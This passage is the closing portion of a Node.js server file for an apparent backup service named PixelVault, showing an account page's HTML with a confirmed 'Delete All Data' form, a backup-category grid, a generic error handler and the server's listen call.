      <form method="POST" action="/account/delete-all" onsubmit="return confirm('Delete all backed-up data permanently?')"><button class="btn btn-danger" type="submit">Delete All Data</button></form>
    </div>
  </div>
  <h2 style="font-size:1rem;margin:16px 0 10px">Backup Categories</h2>
  <div class="grid">${cards}</div>
</main></body></html>`);
  } catch (err) {
    console.error('Server error:', err);
    if (!res.headersSent) sendJson(res, 500, { ok: false, error: 'Internal server error' });
  }
});

server.listen(PORT, HOST, () => {
  console.log(`PixelVault Node.js server listening on http://${HOST}:${PORT}`);
  console.log(`Backup storage: ${BACKUP_DIR}`);
});
